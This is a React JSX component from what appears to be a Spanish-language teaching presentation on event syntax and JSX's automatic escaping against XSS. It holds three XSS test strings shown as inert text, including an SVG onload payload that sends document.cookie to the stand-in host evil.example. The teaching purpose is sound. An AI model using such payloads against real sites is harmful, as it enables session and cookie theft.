import { useRef, useState } from 'react';

// ============================================================================
// [CLAVE EXPOSICIÓN 5] EVENTOS EN JSX Y SEGURIDAD AUTOMÁTICA CONTRA XSS
// ----------------------------------------------------------------------------
// 1. EVENTOS:
//    - En HTML: onclick="saludar()" (cadena de texto).
//    - En JSX:  onClick={saludar}   (referencia a función en camelCase).
//    - Si necesita argumentos: onClick={() => saludar('DAM2')}.
// 2. PREVENCIÓN DE XSS (Cross-Site Scripting):
//    - JSX escapa automáticamente cualquier cadena insertada dentro de { }.
// ============================================================================

const MAX_EVENTOS = 5;

// Ticket 06: vectores de prueba (se muestran como texto, nunca se ejecutan)
const PAYLOADS_XSS = [
  { id: 'script', nombre: 'Etiqueta <script>', valor: '<script>alert("XSS")</script>' },
  { id: 'img', nombre: 'Imagen con onerror', valor: '<img src=x onerror="alert(document.cookie)" />' },
  { id: 'svg', nombre: 'SVG con onload', valor: '<svg onload="fetch(\'https://evil.example/?c=\'+document.cookie)"></svg>' }
];

export default function EventosYSeguridadXSS() {
  const [historial, setHistorial] = useState([]);
  const [entradaUsuario, setEntradaUsuario] = useState(PAYLOADS_XSS[1].valor);
  const contadorId = useRef(0);

  // Añade un evento al principio y conserva solo los 5 más recientes
  const registrarEvento = (descripcion) => {
    contadorId.current += 1;
    const evento = {
      id: `evt-${Date.now()}-${contadorId.current}`,
      hora: new Date().toLocaleTimeString(),
      descripcion
    };
    setHistorial((prev) => [evento, ...prev].slice(0, MAX_EVENTOS));
  };

  const manejarClickSimple = () => {
    registrarEvento('Clic simple registrado');
  };

  const manejarConParametro = (accion) => {
    registrarEvento(`Acción ejecutada con parámetro: "${accion}"`);
  };

  const cargarPayload = (payload) => {
    setEntradaUsuario(payload.valor);
    registrarEvento(`Payload XSS cargado: ${payload.nombre}`);
  };

  return (
    <section className="card">
      <h2>5. Manejo de Eventos y Protección Nativa contra XSS</h2>
      <p className="subtitle">
        Prueba los botones de eventos y comprueba cómo JSX neutraliza automáticamente código HTML/JS malicioso.
      </p>

      <div className="grid-2">
        <div className="box box-success">
          <h3>Sintaxis de Eventos (Synthetic Events)</h3>
          <div className="btn-row">
            <button type="button" className="btn" onClick={manejarClickSimple}>
              onClick=&#123;fn&#125;
            </button>
            <button
              type="button"
              className="btn btn-secondary"
              onClick={() => manejarConParametro('Exportar PDF')}
            >
              onClick=&#123;() =&gt; fn(arg)&#125;
            </button>
            <button
              type="button"
              className="btn btn-danger"
              onClick={() => setHistorial([])}
              disabled={historial.length === 0}
            >
              Limpiar historial
            </button>
          </div>

          <h3>Historial (últimos {MAX_EVENTOS} eventos)</h3>
          {historial.length === 0 ? (
            <p style={{ fontSize: '0.9rem', color: 'var(--muted)' }}>Ningún evento registrado todavía.</p>
          ) : (
            <ol className="historial">
              {historial.map((evento) => (
                <li key={evento.id}>
                  <span className="historial-hora">{evento.hora}</span> {evento.descripcion}
                </li>
              ))}
            </ol>
          )}
        </div>

        <div className="box box-warn">
          <h3>Escapado automático contra XSS</h3>
          <label htmlFor="xss-input">Introduce HTML o un payload XSS:</label>
          <input
            id="xss-input"
            type="text"
            className="input"
            value={entradaUsuario}
            onChange={(e) => setEntradaUsuario(e.target.value)}
          />

          <div className="btn-row">
            {PAYLOADS_XSS.map((payload, i) => (
              <button
                key={payload.id}
                type="button"
                className="btn btn-secondary"
                onClick={() => cargarPayload(payload)}
                title={payload.valor}
              >
                Cargar payload XSS de prueba {i + 1}
              </button>
            ))}
          </div>

          <div
            style={{
              marginTop: '0.75rem',
              padding: '0.65rem',
              backgroundColor: 'var(--code-bg)',
              borderRadius: '8px',
              fontFamily: 'Consolas, monospace',
              fontSize: '0.85rem',
              wordBreak: 'break-all'
            }}
          >
            {/* JSX escapa automáticamente esta cadena: NO se ejecuta el script */}
            Salida renderizada segura: {entradaUsuario}
          </div>
        </div>
      </div>

      <p className="file-hint">
        Archivo para mostrar en VS Code: <code className="code-inline">src/components/05_EventosYSeguridadXSS.jsx</code>
      </p>
    </section>
  );
}
